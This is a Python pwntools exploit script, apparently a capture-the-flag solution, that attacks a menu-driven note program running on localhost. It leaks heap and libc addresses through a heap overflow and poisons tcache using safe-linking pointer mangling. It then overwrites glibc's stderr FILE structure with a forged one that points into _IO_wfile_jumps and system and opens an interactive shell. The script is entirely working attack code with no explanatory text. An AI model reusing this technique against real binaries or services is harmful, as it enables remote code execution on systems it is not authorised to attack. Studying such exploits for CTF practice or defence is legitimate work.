#!/usr/bin/env python3
from pwn import *

exe = context.binary = ELF('chall', checksec=False)
lib = './libc.so.6'
ip = 'localhost'
port = '6796'

def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.REMOTE:
        return remote(ip, port)
    elif args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

gdbscript = '''
b *main+148
    continue
'''.format(**locals())

io = start()
libc = ELF(lib, checksec=False)

def sla(delim, s): io.sendlineafter(delim, s)
def sa(delim, s): io.sendafter(delim, s)
def sl(s): io.sendline(s)
def se(s): io.send(s)
def ru(delim): return io.recvuntil(delim)
def rl(): return io.recvline()
def r(n): return io.recv(n)
def libleak() : return success(f"libc base @ {hex(libc.address)}")
def leak(name, val) : return success(f"{name} value @ {hex(val)}")

def add(index, title, content):
    sl(b'1')
    sla(b'Index (0-6): ', index)
    sla(b'Title: ', title)
    sla(b'Content: ', content)

def add_no_newline(index, title, content):
    sl(b'1')
    sla(b'Index (0-6): ', index)
    sa(b'Title: ', title)
    sa(b'Content: ', content)

def delete(index):
    sl(b'2')
    sla(b'Index (0-6): ', index)

def heap_mangle(baseheap, addr):
    return addr ^ (baseheap >> 12)

with log.progress("Leaking Libc and heap"), context.silent:
    sl(b'67')
    sl(b'admin')
    sl(b'\x00')
    ru(b'[+] Allocated chunk at: ') 
    heap = int(rl()[:-1], 16) - 0x2a0

    add(b'0', b'A', b'A')
    add(b'1', b'B', b'B')
    add(b'2', b'C', b'C')
    add(b'3', b'D', b'D')
    add(b'4', b'E', b'E')
    add(b'5', b'F', b'F')
    add(b'6', b'G', b'G')

    delete(b'0')
    payload1 = flat(
        b'A'*0x148,
        p64(0x0), p64(0x421)
    )
    add(b'0', b'A', payload1)
    delete(b'1')
    add(b'1', b'B', b'B')
    delete(b'2')
    ru(b"Deleting book: ")
    libc.address = u64(rl()[:-1].ljust(8, b'\x00')) - 0x203b20

libleak()
leak('Heap', heap)
leak('stderr', libc.symbols['_IO_2_1_stderr_'])
leak('stderr + 0x68', libc.symbols['_IO_2_1_stderr_'] + 0x68)
leak('stderr + 0x88', libc.symbols['_IO_2_1_stderr_'] + 0x88)
with log.progress("RCE"), context.silent:
    delete(b'0')
    delete(b'6')
    delete(b'5')
    payload2 = flat(
        b'A'*0x148,
        p64(0x0), p64(0x161),
        p64(heap_mangle(heap, libc.symbols['_IO_2_1_stderr_']))
    )
    add(b'5', b'A', payload2)
    add(b'6', b'B', b'B')
    file_base = libc.sym['_IO_2_1_stderr_']
    fake = FileStructure(0)
    fake.flags = u64(b"\x01\x01\x01\x01;sh;")
    fake._IO_write_base = 0
    fake._IO_write_ptr = 1
    fake._lock = file_base - 0x18
    fake.chain = libc.sym['system']
    fake._codecvt = file_base + 0x68
    fake._wide_data = file_base - 0x10
    fake.vtable = libc.sym['_IO_wfile_jumps']
    raw = bytearray(bytes(fake))
    offset = 0xd0
    raw[offset:offset+8] = p64(file_base) # place file_base at file_base + 0xd0 since execute at rax+0x68 which is chain
    fake = bytes(raw)
    add_no_newline(b'0', fake[:7], fake[8:])

    sl(b'3')
info(f'fake length: {len(fake)} or {hex(len(fake))}')
io.interactive()
